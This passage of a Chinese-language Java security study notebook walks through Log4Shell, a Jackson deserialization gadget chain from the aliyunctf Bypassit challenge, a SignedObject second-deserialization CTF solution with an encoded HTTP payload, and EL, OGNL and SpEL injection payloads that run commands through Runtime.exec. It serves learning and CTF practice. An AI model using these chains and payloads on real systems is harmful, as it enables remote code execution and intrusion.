                "}\n";
        System.out.println(text1);
        ParserConfig config = new ParserConfig();
        JSON.parseObject(text1, Object.class, config, Feature.SupportNonPublicField);
    }
}
```

![](./images/149.webp)

除了base64，这个我们在之前解释过了，是因为Fastjson存在一次解码操作，和我们之前的payload还有两个不同的地方，一个是这里用了`_outputProperties`而不是 `outputProperties`，虽然我试了试没有差别还是能打通；另一个不同的地方就是这里 `_tfactory` 传了个空的，我们之前都是赋值成`new TransformerFactoryImpl()`。

首先来看第一个问题，跟了一下，大概是解析的时候有个智能匹配函数`smartMatch`，有多智能呢？比如有一个 JSON key ，可能是 `user_name` 或 `user-name`，他会尝试移除第一个”-“和”_”后重新匹配字段名且忽略大小写，感觉这操作没什么卵用，反而增大了攻击者的攻击范围

![](./images/150.webp)

因此你就算把key改成 `o_utputpRoperties` 这种奇奇怪怪的东西也能打通：

![](./images/151.webp)

接着看到第二个问题，为什么`_tfactory` 可以传个空的，直接给结论，是因为当赋值的值为一个空的Object对象时，会新建一个需要赋值的字段应有的格式的新对象实例：

![](./images/152.webp)

而这个格式来自于定义，比如我们知道 `_tfactory` 的定义其实是：

```
private transient TransformerFactoryImpl _tfactory = null;
```

所以这里直接好心的帮你生成了，传个空的也行。

# Log4j2

`log4j`（**Log for Java**）是一个由 Apache 开发的、功能强大的 Java 日志记录框架。它允许开发者灵活地将日志输出到控制台、文件、数据库等多个目的地，并支持日志分级（如 `INFO`, `DEBUG`, `ERROR`）来控制日志的详细程度。一句话概括，Log4j 是一个为 Java 提供灵活、可配置、支持多种输出目标和日志等级的日志库。

Log4j 的主要由三部分组成：

- **Logger**：负责生成日志。
- **Appender**：日志输出位置（如文件、控制台）。
- **Layout**：日志格式化方式。

这里我们装一个 Log4j 依赖（需要log4j-core-2.14.1.jar和log4j-api-2.14.1.jar），来学习一下这个传奇级的漏洞的由来。

log4j需要创建配置文件 log4j2.xml 来设置日志的输出，一般是放在classpath，也就是src/这里：

```
<?xml version="1.0" encoding="UTF-8"?>
<Configuration status="WARN">
  <Appenders>
    <!-- 控制台输出 -->
    <Console name="Console" target="SYSTEM_OUT">
      <PatternLayout pattern="[%p] %d{yyyy-MM-dd HH:mm:ss} - %m%n"/>
    </Console>
  </Appenders>

  <Loggers>
    <!-- 根日志器 -->
    <Root level="debug">
      <AppenderRef ref="Console"/>
    </Root>
  </Loggers>
</Configuration>
```

然后写代码：

```
package log4j;

import org.apache.logging.log4j.LogManager;
import org.apache.logging.log4j.Logger;

public class Log4j2Demo {
    // 获取 Logger 实例（Log4j2 推荐使用 LogManager）
    private static final Logger logger = LogManager.getLogger(Log4j2Demo.class);

    public static void main(String[] args) {
        logger.debug("这是调试信息");
        logger.info("这是普通信息");
        logger.warn("这是警告信息");
        logger.error("这是错误信息");
    }
}
```

运行后可以看到控制台按照我们设置的格式输出了日志

![](./images/153.webp)

那么为什么这么好用的一个日志库会出现这么严重的漏洞呢？按照log4shell利用细节的描述，攻击者使用 `${}` 关键标识符触发 JNDI 注入漏洞，当程序将用户输入的数据进行日志记录时，即可触发此漏洞，成功利用此漏洞可以在目标服务器上执行任意代码。

在 Log4j2 中提供的众多特性中，其中一个就是 Property Support。这个特性让使用者可以引用配置中的属性，或传递给底层组件并动态解析。这些属性来自于配置文件中定义的值、系统属性、环境变量、ThreadContext、和事件中存在的数据，用户也可以提供自定义的 Lookup 组件来配置自定义的值。这个 Lookup & Substitution 的过程，就是本次漏洞的关键点。提供 Lookup 功能的组件需要实现 `org.apache.logging.log4j.core.lookup.StrLookup` 接口，并通过配置文件进行设置，而 Lookup 支持jndi，这就成为了本次漏洞的触发点。

本地复现起来极为简单，首先用 JNDIExploit-1.4-SNAPSHOT.jar 起一个恶意jndi服务，然后用 `logger.info` 记录我们的恶意payload即可：

```
package log4j;

import org.apache.logging.log4j.LogManager;
import org.apache.logging.log4j.Logger;

public class log4j_vul {
    static Logger logger = LogManager.getLogger();

    public static void main(String[] args) {
        //用input局部变量来模拟入侵者输入的内容
        String input = "${jndi:ldap://127.0.0.1:1389/Basic/Command/calc.exe}";
        //这里直接用log4j输入
        logger.error(input);
    }
}
```

![](./images/154.webp)

正因为触发起来简单，更证明了这个漏洞的危害之大。

首先，Log4j2 使用 `org.apache.logging.log4j.core.pattern.MessagePatternConverter` 来对日志消息进行处理，在实例化 MessagePatternConverter 时会从 Properties 及 Options 中获取配置来判断是否需要提供 Lookups 功能：

![](./images/155.webp)

我们可以看到是否开启lookup是来自这行 `Constants.FORMAT_MESSAGES_PATTERN_DISABLE_LOOKUPS || noLookupsIdx >= 0`，而这个值默认是 false，因此nolooksup默认是false，也就是说lookups默认开启了：

![](./images/156.webp)

在获取信息后，log4j会对信息进行一次format，也就是格式化

![](./images/157.webp)

关键点在

```
if (this.config != null && !this.noLookups) {
                for(int i = offset; i < workingBuilder.length() - 1; ++i) {
                    if (workingBuilder.charAt(i) == '$' && workingBuilder.charAt(i + 1) == '{') {
                        String value = workingBuilder.substring(offset, workingBuilder.length());
                        workingBuilder.setLength(offset);
                        workingBuilder.append(this.config.getStrSubstitutor().replace(event, value));
                    }
                }
            }
```

这段代码的意思是若 `this.config` 存在，且没有禁用 lookup 功能，他就会从 `offset` 开始，扫描字符串中是否包含 `${` 字符串，找到 `${` 后，取出从 `offset` 到末尾的字符串，这部分是包含变量的部分，然后把 `workingBuilder` 的长度截断为 `offset`，也就是删除 `${...}` 开始之后的部分，为后续追加替换结果做准备，最后是最关键的一句代码 `workingBuilder.append(this.config.getStrSubstitutor().replace(event, value))`，他会使用 Log4j 的 `StrSubstitutor` 对象来替换 `${...}` 中的内容，例如，`${java:version}` 会被替换为实际的 Java 版本，`${jndi:ldap://...}` 会触发远程 JNDI 查找。

我们来看看这个 `StrSubstitutor` ，可以看到这里在没有匹配到变量赋值或处理结束后，将会调用 `resolveVariable` 方法解析满足 Lookup 功能的语法，并执行相应的 lookup ，将返回的结果替换回原字符串后，再次调用 `substitute` 方法进行递归解析：

![](./images/158.webp)

而这个 `resolveVariable` 则调用 `this.variableResolver#lookup` 方法进行处理，可以看到它处理的内容是${}里面被提取的东西，也就是我们的payload：jdni:xxxx：

![](./images/159.webp)

而这个lookup其实是一个代理类 `Interpolator`，这个代理类会代理所有的 `StrLookup` 实现类，他会在初始时创建一个 `strLookupMap` ，将一些 lookup 功能关键字和处理类进行映射。我们来看到这个lookup的实现，他首先查找变量中冒号的位置，目的是提取 `${prefix:name}` 中的 `prefix` 和 `name`：

![](./images/160.webp)

在prefix和name断点，可以看到它就分别提取出来了 `jndi` 和 `ldap://127.0.0.1:1389/Basic/Command/calc.exe`

![](./images/161.webp)

然后可以看到它进行了 `(StrLookup)this.strLookupMap.get(prefix)`，也就是去查找是否存在对应的解析器，这个`strLookupMap`就是我们最开始提过的映射表：

![](./images/162.webp)

取到了解析器之后，就会执行lookup，最后进行jndi注入了：

![](./images/163.webp)

# Jackson反序列化(aliyunctf Bypassit)

Jackson反序列化，或者说aliyunctf Bypassit这条链子每次打比赛都经常提到身边的人提到，感觉在java反序列化中还挺重要的，这次来跟一跟。

当时题目的依赖极其简单，基本上就是得找一条原生的链子：

```
    <dependencies>
        <dependency>
            <groupId>org.springframework.boot</groupId>
            <artifactId>spring-boot-starter-web</artifactId>
        </dependency>

        <dependency>
            <groupId>org.springframework.boot</groupId>
            <artifactId>spring-boot-starter-test</artifactId>
            <scope>test</scope>
        </dependency>
    </dependencies>
```

当然，实际上需要的依赖甚至比这个还简单，我们主要是用到了
spring-boot-starter-web里的jackson，具体而言是 jackson-annotations-2.13.3.jar、jackson-core-2.13.3.jar和jackson-databind-2.13.3.jar

看名字大伙可能就隐隐感觉，这个 Jackson 反序列化会不会和 Fastjson反序列化有什么相似之处呢？实际上还真有，Jackson 反序列化和核心与 Fastjson 打 TemplatesImpl 的打法差不多，都是想办法调用 `OutputProperties` 的 `getter`

在jackson中，`POJONode#toString` 方法可以调用getter方法，调用过程大致如下：

```
BaseJsonNode#toString
  InternalNodeMapper#nodeToString
    ObjectWriter#writeValueAsString
      ObjectWriter#_writeValueAndClose
        DefaultSerializerProvider#serializeValue
          DefaultSerializerProvider#_serialize
            BeanSerializer#serialize
              BeanSerializerBase#serializeFields
                BeanPropertyWriter#serializeAsField
```

我们来跟一下，看看为什么 `POJONode#toString` 能够调用对应类对象的getter方法，首先你在 `POJONode` 里其实是搜不到一个 `toString` 方法的实现的：

![](./images/164.webp)

所以我们说的 `POJONode#toString` 其实调用的是它父类的 `toString`，甚至于其实 `ValueNode` 里也没有`toString`，调用的是 `ValueNode` 的父类 `BaseJsonNode` 里的`toString`：

![](./images/165.webp)

再来看看这个 `InternalNodeMapper#nodeToString` ，具体实现也比较简单，也就是继续调用了 `ObjectWriter#writeValueAsString` ：

![](./images/166.webp)

我们再来看到 `ObjectWriter#writeValueAsString` ，它的作用其实是将一个 Java 对象序列化为 JSON 字符串，是不是有点眼熟？是的，Fastjson里也有，并且Fastjson转换的同时会自动调用getter，事实上 `writeValueAsString` 也有类似的功能，它也会自动的调用 getter：

![](./images/167.webp)

最终的触发点在 `BeanPropertyWriter#serializeAsField`，它会调用对应属性值的getter方法进行赋值。

![](./images/168.webp)

因此我们现在知道了 `POJONode#toString` 会调用getter，只要利用它触发 `getOutputProperties` 就喜提RCE了，那么现在我们需要找到一个地方来触发 `toString` ，这里用到的是 `BadAttributeValueExpException#readObject`，这是一个原生类，在`readObject`的时候就触发了 `toString`，可谓非常的美妙，直接把链子串起来了：

![](./images/169.webp)

写payload也不难，也就是在原本的 `TemplatesImpl` 链子的基础上加了三行代码，首先实例化一个 `POJONode`，然后把恶意 `templates` 传进去，这样在触发 `BaseJsonNode#toString` 就会触发我们的对象 `templates` 里的 `getter` 然后触发 `TemplatesImpl#getOutputProperties` 执行恶意代码：

```
POJONode node = new POJONode(templates);
```

然后实例化一个对象 `BadAttributeValueExpException` ，我们先传一个 null 进去，否则从上面的图里可以看到它会在创建的时候就触发toString，然后把这个 `val` 属性为恶意的 `POJONode` 对象 `node`，然后在反序列化执行 `readObject` 的时候就会触发(本地调试的时候注意一个问题，IDEA默认会自动调用toString，记得去setting里把这个关了)：

```
BadAttributeValueExpException val = new BadAttributeValueExpException(null);
setFieldValue(val, "val", node);
```

注意这里还有一个坑点，如果你直接序列化会出现报错：

![](./images/170.webp)

Java在`writeObject`序列化的时候，如果序列化的类实现了`writeReplace`方法，就会调用并做检查，而我们的 `BaseJsonNode`恰好就实现了这个`writeReplace`，解决办法就是直接去把他删了，这里可以直接在原本的代码里加一句这个：

```
try {
            ClassPool pool = ClassPool.getDefault();
            CtClass jsonNode = pool.get("com.fasterxml.jackson.databind.node.BaseJsonNode");
            CtMethod writeReplace = jsonNode.getDeclaredMethod("writeReplace");
            jsonNode.removeMethod(writeReplace);
            ClassLoader classLoader = Thread.currentThread().getContextClassLoader();
            jsonNode.toClass(classLoader, null);
        } catch (Exception e) {
}
```

完整的代码：

```
package com;

import com.fasterxml.jackson.databind.node.POJONode;
import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;
import com.sun.org.apache.xalan.internal.xsltc.trax.TransformerFactoryImpl;
import javassist.ClassPool;
import javassist.CtClass;
import javassist.CtMethod;

import javax.management.BadAttributeValueExpException;
import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.ObjectInputStream;
import java.io.ObjectOutputStream;
import java.lang.reflect.Field;

public class AliyunBypassIt {

    public static void setFieldValue(Object obj, String fieldName, Object value) throws Exception {
        Field field = obj.getClass().getDeclaredField(fieldName);
        field.setAccessible(true);
        field.set(obj, value);
    }

    public static void main(String[] args) throws Exception {

        try {
            ClassPool pool = ClassPool.getDefault();
            CtClass jsonNode = pool.get("com.fasterxml.jackson.databind.node.BaseJsonNode");
            CtMethod writeReplace = jsonNode.getDeclaredMethod("writeReplace");
            jsonNode.removeMethod(writeReplace);
            ClassLoader classLoader = Thread.currentThread().getContextClassLoader();
            jsonNode.toClass(classLoader, null);
        } catch (Exception e) {
        }

        ClassPool pool = ClassPool.getDefault();
        pool.insertClassPath("C:\\Users\\24254\\Desktop\\java笔记\\java-top-speed\\src\\shiroTest");
        CtClass clazzz = pool.get("EvilTest");
        byte[] code = clazzz.toBytecode();
        TemplatesImpl templates = new TemplatesImpl();
        setFieldValue(templates, "_bytecodes", new byte[][]{code});
        setFieldValue(templates, "_name", "HelloTemplatesImpl");
        setFieldValue(templates, "_tfactory", new TransformerFactoryImpl());

        POJONode node = new POJONode(templates);
        BadAttributeValueExpException val = new BadAttributeValueExpException(null);
        setFieldValue(val, "val", node);

        ByteArrayOutputStream barr = new ByteArrayOutputStream();
        ObjectOutputStream oos = new ObjectOutputStream(barr);
        oos.writeObject(val);
        oos.close();

        System.out.println(barr);
        ObjectInputStream ois = new ObjectInputStream(new ByteArrayInputStream(barr.toByteArray()));
        Object o = (Object) ois.readObject();
    }
}
```

![](./images/171.webp)

# 二次反序列化（2023巅峰极客 BabyURL）

这里用一下大头哥的附件：<https://www.yuque.com/attachments/yuque/0/2023/zip/28160573/1689934091638-4a2e9513-6170-4d11-819e-1ff4c4a80322.zip>

当年这道题能直接用Bypassit1里那条原生的Jackson反序列化链子打通，不过应该不是预期解，预期解是利用SignedObject实现二次反序列化绕过黑名单。

首先可以看到一个很明显的反序列化接口：

![](./images/172.webp)

这不过这里它是自己实现的对象输入流，做了一些过滤：

![](./images/173.webp)

```
 protected Class<?> resolveClass(ObjectStreamClass desc) throws IOException, ClassNotFoundException {
        String className = desc.getName();
        String[] denyClasses = new String[]{"java.net.InetAddress", "org.apache.commons.collections.Transformer", "org.apache.commons.collections.functors", "com.yancao.ctf.bean.URLVisiter", "com.yancao.ctf.bean.URLHelper"};
        String[] var4 = denyClasses;
        int var5 = denyClasses.length;

        for(int var6 = 0; var6 < var5; ++var6) {
            String denyClass = var4[var6];
            if (className.startsWith(denyClass)) {
                throw new InvalidClassException("Unauthorized deserialization attempt", className);
            }
        }

        return super.resolveClass(desc);
    }
```

并且反序列化入口是自己实现的，这个URLHelper，可惜进了黑名单，作用大概就是在对象被反序列化的时候，访问一个 URL，并把访问结果写入 `/tmp/file` 文件中。：

![](./images/174.webp)

只不过这个访问做了一个小校验，不过我们只需要用大小写就能绕过了（FILE://），简单来说是一个任意文件读：

![](./images/175.webp)

上面的东西都进了黑名单，所以打法就是二次反序列化绕过第一次反序列化检验里的黑名单，利用`SignObject#getObject`：

![](./images/176.webp)

那么如何调用getObject呢？那当然是经典的getter了，当时依赖里有jackson，利用jackson里的BaseJsonNode触发getter，打法有点类似，利用`BadAttributeValueExpException#readObject`触发`POJONode#toString`接着触发getter。

提取依赖的方法：

```
# 解压 jar
mkdir tmp && cd tmp
jar xf ../ctf-0.0.1-SNAPSHOT.jar

# 进入 BOOT-INF/classes 目录
cd BOOT-INF/classes

# 重新打一个标准 jar
jar cf ../../../ctf-lib.jar .
```

然后代码如下：

```
import com.fasterxml.jackson.databind.node.POJONode;
import com.yancao.ctf.bean.URLHelper;
import com.yancao.ctf.bean.URLVisiter;
import javassist.ClassPool;
import javassist.CtClass;
import javassist.CtMethod;

import javax.management.BadAttributeValueExpException;
import java.io.ByteArrayOutputStream;
import java.io.ObjectOutputStream;
import java.lang.reflect.Field;
import java.security.*;
import java.util.Base64;

public class BabyUrl {

    public static void setFieldValue(Object obj, String fieldName, Object value) throws Exception {
        Field field = obj.getClass().getDeclaredField(fieldName);
        field.setAccessible(true);
        field.set(obj, value);
    }

    public static void main(String[] args) throws Exception {
        URLHelper handler = new URLHelper("File:///flag");
        handler.visiter = new URLVisiter();

        KeyPairGenerator keyPairGenerator = KeyPairGenerator.getInstance("DSA");
        keyPairGenerator.initialize(1024);
        KeyPair keyPair = keyPairGenerator.genKeyPair();
        PrivateKey privateKey = keyPair.getPrivate();
        Signature signingEngine = Signature.getInstance("DSA");
        SignedObject signedObject = new SignedObject(handler, privateKey, signingEngine);

        try {
            ClassPool pool = ClassPool.getDefault();
            CtClass jsonNode = pool.get("com.fasterxml.jackson.databind.node.BaseJsonNode");
            CtMethod writeReplace = jsonNode.getDeclaredMethod("writeReplace");
            jsonNode.removeMethod(writeReplace);
            ClassLoader classLoader = Thread.currentThread().getContextClassLoader();
            jsonNode.toClass(classLoader, null);
        } catch (Exception e) {
        }

        POJONode node = new POJONode(signedObject);
        BadAttributeValueExpException val = new BadAttributeValueExpException(null);

        setFieldValue(val, "val", node);

        ByteArrayOutputStream baos = new ByteArrayOutputStream();
        ObjectOutputStream oos = new ObjectOutputStream(baos);
        oos.writeObject(val);
        oos.close();
        System.out.println(new String(Base64.getEncoder().encode(baos.toByteArray())));
    }
}
```

用头哥的环境起一个：

```
docker run -it -d -p 12345:8080 -e FLAG=flag{8382843b-d3e8-72fc-6625-ba5269953b23} lxxxin/dfjk2023_babyurl
```

这里我直接用chmod 777 /flag了（注意payload需要url编码，在cyberchef里选encode all special chars）：

```
GET /hack?payload=rO0ABXNyAC5qYXZheC5tYW5hZ2VtZW50LkJhZEF0dHJpYnV0ZVZhbHVlRXhwRXhjZXB0aW9u1Ofaq2MtRkACAAFMAAN2YWx0ABJMamF2YS9sYW5nL09iamVjdDt4cgATamF2YS5sYW5nLkV4Y2VwdGlvbtD9Hz4aOxzEAgAAeHIAE2phdmEubGFuZy5UaHJvd2FibGXVxjUnOXe4ywMABEwABWNhdXNldAAVTGphdmEvbGFuZy9UaHJvd2FibGU7TAANZGV0YWlsTWVzc2FnZXQAEkxqYXZhL2xhbmcvU3RyaW5nO1sACnN0YWNrVHJhY2V0AB5bTGphdmEvbGFuZy9TdGFja1RyYWNlRWxlbWVudDtMABRzdXBwcmVzc2VkRXhjZXB0aW9uc3QAEExqYXZhL3V0aWwvTGlzdDt4cHEAfgAIcHVyAB5bTGphdmEubGFuZy5TdGFja1RyYWNlRWxlbWVudDsCRio8PP0iOQIAAHhwAAAAAXNyABtqYXZhLmxhbmcuU3RhY2tUcmFjZUVsZW1lbnRhCcWaJjbdhQIABEkACmxpbmVOdW1iZXJMAA5kZWNsYXJpbmdDbGFzc3EAfgAFTAAIZmlsZU5hbWVxAH4ABUwACm1ldGhvZE5hbWVxAH4ABXhwAAAALXQAB0JhYnlVcmx0AAxCYWJ5VXJsLmphdmF0AARtYWluc3IAJmphdmEudXRpbC5Db2xsZWN0aW9ucyRVbm1vZGlmaWFibGVMaXN0%2FA8lMbXsjhACAAFMAARsaXN0cQB%2BAAd4cgAsamF2YS51dGlsLkNvbGxlY3Rpb25zJFVubW9kaWZpYWJsZUNvbGxlY3Rpb24ZQgCAy173HgIAAUwAAWN0ABZMamF2YS91dGlsL0NvbGxlY3Rpb247eHBzcgATamF2YS51dGlsLkFycmF5TGlzdHiB0h2Zx2GdAwABSQAEc2l6ZXhwAAAAAHcEAAAAAHhxAH4AFXhzcgAsY29tLmZhc3RlcnhtbC5qYWNrc29uLmRhdGFiaW5kLm5vZGUuUE9KT05vZGUAAAAAAAAAAgIAAUwABl92YWx1ZXEAfgABeHIALWNvbS5mYXN0ZXJ4bWwuamFja3Nvbi5kYXRhYmluZC5ub2RlLlZhbHVlTm9kZQAAAAAAAAABAgAAeHIAMGNvbS5mYXN0ZXJ4bWwuamFja3Nvbi5kYXRhYmluZC5ub2RlLkJhc2VKc29uTm9kZQAAAAAAAAABAgAAeHBzcgAaamF2YS5zZWN1cml0eS5TaWduZWRPYmplY3QJ%2F71oKjzV%2FwIAA1sAB2NvbnRlbnR0AAJbQlsACXNpZ25hdHVyZXEAfgAbTAAMdGhlYWxnb3JpdGhtcQB%2BAAV4cHVyAAJbQqzzF%2FgGCFTgAgAAeHAAAAC4rO0ABXNyAB1jb20ueWFuY2FvLmN0Zi5iZWFuLlVSTEhlbHBlcgAAAAAAAAABAgACTAADdXJsdAASTGphdmEvbGFuZy9TdHJpbmc7TAAHdmlzaXRlcnQAIExjb20veWFuY2FvL2N0Zi9iZWFuL1VSTFZpc2l0ZXI7eHB0AAxGaWxlOi8vL2ZsYWdzcgAeY29tLnlhbmNhby5jdGYuYmVhbi5VUkxWaXNpdGVyTECyy3jST0ACAAB4cHVxAH4AHQAAAC8wLQIVAIGev89CFNeOEwvxshHxaoduhvEHAhRywqBatdVYYiAdDKuZ3djtwWkT%2FXQAA0RTQQ%3D%3D HTTP/1.1
Host: localhost:12345
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:138.0) Gecko/20100101 Firefox/138.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2
Accept-Encoding: gzip, deflate, br
Connection: close
Upgrade-Insecure-Requests: 1
Priority: u=0, i
```

![](./images/177.webp)

# 表达式注入

参考[evo1ution](https://evo1ution.cn/2024/05/09/java-el/)以及这个[黑马SpringMVC教程全套视频教程](https://www.bilibili.com/video/BV1ZF411G7eP/?spm_id_from=333.337.search-card.all.click&vd_source=16cf8e1b1425f8796a66156a5cdc0fd6)的入门案例本地搭了一个服务。

## EL表达式

EL 表达式（**Expression Language**，表达式语言）是 Java EE（主要在 JSP 和 JSF 中）引入的一种简洁语法，用来**访问数据、调用方法、进行简单逻辑运算**。常见于 JSP 页面，用 `${}` 包裹表达式。

maven里加个配置：

```
<dependency>
      <groupId>junit</groupId>
      <artifactId>junit</artifactId>
      <version>3.8.1</version>
      <scope>test</scope>
 </dependency>
```

然后刷新一下，controller里加一个简单的测试类：

```
package com.itheima.controller;

public class ELFunc {
    public static String doSomething(String string) {
        return "Hello " + string + " !";
    }
}
```

然后在`WEB-INF`目录下创建`test.tld`

```
<?xml version="1.0" encoding="UTF-8"?>
<taglib version="2.0" xmlns="http://java.sun.com/xml/ns/j2ee"
        xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"
        xsi:schemaLocation="http://java.sun.com/xml/ns/j2ee http://java.sun.com/xml/ns/j2ee/web-jsptaglibrary_2_0.xsd">
    <tlib-version>1.0</tlib-version>
    <short-name>ELFunc</short-name>
    <uri>http://localhost:8080/springmvc_01_quickstart_war/ELFunc</uri>
    <function>
        <name>doSomething</name>
        <function-class>com.itheima.controller.ELFunc</function-class>
        <function-signature> java.lang.String doSomething(java.lang.String)</function-signature>
    </function>
</taglib>
```

最后在webapp目录创一个eltest.jsp：

```
<%@ page contentType="text/html;charset=UTF-8" language="java" %>
<%@ page isELIgnored="false" %> <%-- 这里是开启EL表达式 --%>
<%@taglib uri="http://localhost:8080/springmvc_01_quickstart_war/ELFunc" prefix="ELFunc"%>
<html>
<head>
    <title>ElTest</title>
</head>
<body>
${ELFunc:doSomething("fushuling")}
</body>
</html>
```

具体语法参考这个[浅析EL表达式注入漏洞](https://xz.aliyun.com/news/7287)，反正经过上面的一通操作，你访问[http://localhost:8080/springmvc_01_quickstart_war/eltest.jsp](http://localhost:8080/springmvc_01_quickstart_war/ELFunc)应该就有东西了，这就说明搭好了：

![](./images/178.webp)

从文章里抄的通用poc：

```
//对应于JSP页面中的pageContext对象（注意：取的是pageContext对象）
${pageContext}

//获取Web路径
${pageContext.getSession().getServletContext().getClassLoader().getResource("")}

//文件头参数
${header}

//获取webRoot
${applicationScope}

//执行命令
${pageContext.request.getSession().setAttribute("a",pageContext.request.getClass().forName("java.lang.Runtime").getMethod("getRuntime",null).invoke(null,null).exec("calc").getInputStream())}
```

比如如果jsp代码里出现了这个poc，就会直接弹计算器，非常的炫酷：

```
${pageContext.setAttribute("a","".getClass().forName("java.lang.Runtime").getMethod("exec","".getClass()).invoke("".getClass().forName("java.lang.Runtime").getMethod("getRuntime").invoke(null),"calc.exe"))}
```

![](./images/179.webp)

只不过一般而言，我们也没办法直接控制JSP里的EL表达式，目前已知的EL表达式注入漏洞都是框架层面服务端执行的EL表达式外部可控导致的，比如我们下面介绍的这个CVE-2011-2730。

首先装上依赖：

```
<dependency>
    <groupId>de.odysseus.juel</groupId>
    <artifactId>juel-api</artifactId>
    <version>2.2.7</version>
</dependency>
<dependency>
    <groupId>de.odysseus.juel</groupId>
    <artifactId>juel-spi</artifactId>
    <version>2.2.7</version>
</dependency>
<dependency>
    <groupId>de.odysseus.juel</groupId>
    <artifactId>juel-impl</artifactId>
    <version>2.2.7</version>
</dependency>
```

CVE-2011-2730 是 Spring Framework 中的一个安全漏洞，影响了早期版本（如 2.5.6.SEC02 及更早版本，以及 3.0.0 至 3.0.5）。该漏洞源于在支持表达式语言（EL）的容器中，某些 Spring 标签（如 `<spring:message>`、`<spring:bind>` 等）中的 EL 表达式被评估了两次，这可能允许攻击者通过精心构造的输入获取敏感信息，如内部服务器信息、类路径、工作目录和会话 ID。

这里我们写一个恶意代码例子：

```
package com.itheima.controller;

import de.odysseus.el.ExpressionFactoryImpl;
import de.odysseus.el.util.SimpleContext;

import javax.el.ExpressionFactory;
import javax.el.ValueExpression;

public class ELShell {
    public static void main(String[] args) {
        ExpressionFactory expressionFactory = new ExpressionFactoryImpl();
        SimpleContext simpleContext = new SimpleContext();
        String shell = "${''.getClass().forName('java.lang.Runtime').getMethod('exec',''.getClass()).invoke(''.getClass().forName('java.lang.Runtime').getMethod('getRuntime').invoke(null),'calc')}";
        // 利用ScriptEngine调用JS引擎绕过
        // String shell = "${''.getClass().forName(\"javax.script.ScriptEngineManager\").newInstance().getEngineByName(\"JavaScript\").eval(\"java.lang.Runtime.getRuntime().exec('calc')\")}";
        ValueExpression valueExpression = expressionFactory.createValueExpression(simpleContext, shell, String.class);
        System.out.println(valueExpression.getValue(simpleContext));
    }
}
```

![](./images/180.webp)

## OGNL表达式

OGNL（**Object-Graph Navigation Language**）是一种表达式语言，主要用于在 Java 对象图中读取和设置属性值。它最早用于 WebWork 框架（Struts2 的前身），后来也广泛用于 Struts2 等框架中，支持属性导航、集合操作、调用方法等复杂操作。

OGNL 类似于 EL 表达式（`${}`），但功能更强：

- **对象图遍历**（object graph navigation）—— 可以通过 `person.address.city` 一层层取值。
- **方法调用** —— 可以执行 `user.getName()`。
- **集合访问** —— 可以访问 `users[0].name`。
- **静态方法调用** —— 可以调用 `@java.lang.Math@random()`。
- **运算符支持** —— 可以执行 `age > 18 ? 'adult' : 'child'`。

首先装依赖

```
<dependency>
      <groupId>ognl</groupId>
      <artifactId>ognl</artifactId>
      <version>2.7.3</version>
    </dependency>
```

具体语法参考[一文读懂OGNL漏洞](https://xz.aliyun.com/news/9930)，常见的用法有：

```
//访问属性
name
user.name
person.address.city
```

```
//调用方法
user.getUsername()
```

```
//调用静态方法
@java.lang.Runtime@getRuntime().exec('calc')
```

比如看到我们下面这个代码示例：

```
package com.itheima.controller;

import ognl.Ognl;
import ognl.OgnlContext;

import java.util.HashMap;
import java.util.Map;

public class OgnlTest {
    public static void main(String[] args) throws Exception {
        OgnlContext context = new OgnlContext();

        // 普通对象操作
        User user = new User();
        user.setName("塔菲");
        context.put("user", user);

        Object expr1 = Ognl.parseExpression("name");
        System.out.println("user.name: " + Ognl.getValue(expr1, context, user)); // 输出塔菲

        // Map取值
        Map<String, String> map = new HashMap<>();
        map.put("key", "value");
        context.put("map", map);

        Object expr2 = Ognl.parseExpression("#map['key']");
        System.out.println("map.key: " + Ognl.getValue(expr2, context, context.getRoot()));

        // 调用方法
        Object expr3 = Ognl.parseExpression("'hello'.toUpperCase()");
        System.out.println(Ognl.getValue(expr3, context, context.getRoot())); // 输出：HELLO

        // 命令执行演示
        Object expr4 = Ognl.parseExpression(
                "@java.lang.Runtime@getRuntime().exec('calc.exe')"
        );
        Ognl.getValue(expr4, context, context.getRoot());
    }

    public static class User {
        private String name;
        public String getName() { return name; }
        public void setName(String name) { this.name = name; }
    }
}
```

![](./images/181.webp)

一些常用的payload：

```
// 获取 Context 里面的变量.
 #user
 #user.name

// 使用 Runtime 执行系统命令.
@java.lang.Runtime@getRuntime().exec("open -a Calculator")

// 使用 Processbuilder 执行系统命令.
(new java.lang.ProcessBuilder(new java.lang.String[]{"open", "-a", "Calculator"})).start()

// 获取当前路径.
@java.lang.System@getProperty("user.dir")
```

只不过Ognl>=3.1.25、Ognl>=3.2.12配置了黑名单检测，主要是在 `OgnlRuntime.invokeMethod` 中，添加了黑名单断，包括大部分可以用于命令执行的类：`OgnlContext`、`Runtime`、`ClassLoader`、`ProcessBuilder`等等，所以就打不通了。

## SPEL表达式

SpEL（Spring Expression Language）是 Spring Framework 提供的一种强大的表达式语言，它支持在运行时查询和操作对象图。SpEL 通常用于配置文件、注解和 Spring Bean 定义中，例如用于条件判断、动态赋值、调用方法等。

SpEL 的基本语法格式是`${ expression }`，表达式写在 `#{}` 中，Spring 会在运行时解析它，SpEL 支持的功能包括：

| 功能 | 示例 | 说明 |
| --- | --- | --- |
| 字面值 | `#{123}`, `#{'hello'}` | 支持数字、字符串、布尔 |
| 访问对象属性 | `#{person.name}` | 访问 Bean 的属性 |
| 调用方法 | `#{person.getName()}` | 运行时调用对象方法 |
| 算术运算 | `#{1 + 2}`, `#{price * 0.9}` | 支持 `+ - * / %` |
| 逻辑运算 | `#{age > 18}`, `#{flag && !done}` | 比较和布尔逻辑 |
| 三元表达式 | `#{age > 18 ? 'adult' : 'child'}` | 条件判断 |
| 集合操作 | `#{list[0]}`, `#{map['key']}` | 支持下标访问 |
| 安全导航 | `#{user?.name}` | 避免 NullPointerException |
| Bean 引用 | `#{@myBean.someProperty}` | 注入 Spring Bean |
| 反射调用类方法 | `#{T(java.lang.Math).random()}` | 用 `T()` 调用静态类方法 |
| 正则匹配 | `#{name matches '[A-Z].*'}` | 字符串正则匹配 |
| 构造对象 | `#{new java.util.Date()}` | 创建 Java 对象 |

这里的T中的内容会被解析为对应的类：

```
package com.itheima.controller;

import org.springframework.expression.Expression;
import org.springframework.expression.ExpressionParser;
